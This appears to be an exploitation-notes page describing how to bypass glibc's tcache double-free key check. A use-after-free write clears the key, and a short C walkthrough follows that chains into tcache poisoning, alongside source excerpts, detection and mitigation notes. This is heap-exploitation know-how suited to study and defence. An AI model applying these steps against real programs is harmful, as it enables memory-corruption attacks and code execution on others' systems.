# tcache key bypass

> Overwrite the `key` field that glibc 2.29+ stamps into freed tcache chunks so the double-free guard no longer recognizes the chunk and a second free succeeds.

## Mechanism

!!! note
    glibc 2.29 added a second field to the tcache overlay purely to catch
    double frees:

    ```c
    typedef struct tcache_entry
    {
      struct tcache_entry *next;
      /* This field exists to detect double frees.  */
      uintptr_t key;
    } tcache_entry;
    ```

    `tcache_put` stamps every freed chunk with a process-wide `tcache_key`
    (`static uintptr_t tcache_key;`, randomized via `getrandom` in 2.34+):

    ```c
    e->key = tcache_key;   // "Mark this chunk as in the tcache"
    ```

    On `free`, `_int_free` checks that mark *before* pushing again:

    ```c
    tcache_entry *e = (tcache_entry *) chunk2mem (p);
    if (__glibc_unlikely (e->key == tcache_key))
      {
        tcache_entry *tmp;
        size_t cnt = 0;
        for (tmp = tcache->entries[tc_idx]; tmp;
             tmp = REVEAL_PTR (tmp->next), ++cnt)
          {
            if (cnt >= mp_.tcache_count)
              malloc_printerr ("free(): too many chunks detected in tcache");
            if (tmp == e)
              malloc_printerr ("free(): double free detected in tcache 2");
          }
      }
    ```

    The guard is **two-stage**: the cheap `e->key == tcache_key` test, and only
    if it matches, a walk of the bin to confirm `p` is really present. The
    weakness: the key lives *in the user data of the freed chunk*. If you can
    write one byte there after the first free, `e->key != tcache_key` and the
    expensive confirming walk is skipped entirely — the second `free()` proceeds
    straight to `tcache_put`.

## Walkthrough

The bypass needs a [use-after-free](use-after-free.md) write into the freed
chunk (or any overlap that reaches offset `+0x8` of its user data):

```c
long *a = malloc(0x40);

free(a);                  // tcache_put: a->key = tcache_key
// free(a);               // <-- would abort: "free(): double free detected in tcache 2"

a[1] = 0;                 // UAF: clobber the key field (user offset +8 == e->key)

free(a);                  // key no longer matches -> guard skipped -> a freed AGAIN
```

Now the tcache bin contains `a` twice (a [tcache dup](tcache-dup.md)); the rest
is poisoning:

```c
long *b = malloc(0x40);            // pops a
b[0] = (long)(target ^ (((long)b) >> 12));   // safe-linking-aware next overwrite (2.32+)
malloc(0x40);                      // pops a again
long *x = malloc(0x40);            // pops &target
```

**Expected output:** without `a[1]=0` the program dies with
`free(): double free detected in tcache 2`; with the key cleared, both frees
succeed and the subsequent `malloc`s return overlapping/controlled pointers.

??? example "Why clearing to 0 works"
    `tcache_key` is a nonzero random value (2.34+) or a `tcache`-struct pointer
    (2.29–2.33). Any value other than the live `tcache_key` defeats the cheap
    test. Zeroing is convenient but any single differing byte suffices, which is
    why an off-by-one or partial overwrite into the key is enough.

!!! warning
    The check only fires for chunks whose computed size maps to a valid tcache
    index. It does **not** protect `tcache_get` — there is no key check on
    allocation — so [tcache poisoning](tcache-poisoning.md) is unaffected
    regardless of the key. Also, the guard cannot catch a double-free split
    across two threads (each thread has its own `tcache`).

## Detection

A freed tcache chunk whose `key` field has been mutated, or a bin whose
`counts` and linked-list length disagree, is anomalous. The
`free(): too many chunks detected in tcache` and
`free(): double free detected in tcache 2` aborts are glibc's own runtime
detections; hardened allocators (Scudo, hardened_malloc) reject reuse outright.

## Mitigation

- glibc 2.34 made `tcache_key` cryptographically random (`getrandom`), removing
  the ASLR/heap-pointer leak the 2.29–2.33 key offered and forcing a real UAF
  write to bypass it.
- 2.32 safe-linking mangles `next`, so post-bypass poisoning must derive the
  mangled pointer.
- The guard is intentionally cheap and best-effort; it stops *accidental* double
  frees and naive exploits but is fully bypassable given any write into the
  freed chunk.

## References

- [glibc 2.35 malloc/malloc.c — tcache_entry, tcache_key, _int_free double-free check](https://raw.githubusercontent.com/bminor/glibc/glibc-2.35/malloc/malloc.c)
- [Tcache Keys (ir0nstone notes)](https://ir0nstone.gitbook.io/notes/binexp/heap/tcache-keys)
- [malloc: tcache double free check — glibc commit bcdaad21](https://gitlab.com/freedesktop-sdk/mirrors/sourceware/glibc/commit/bcdaad21d4635931d1bd3b54a7894276925d081d)
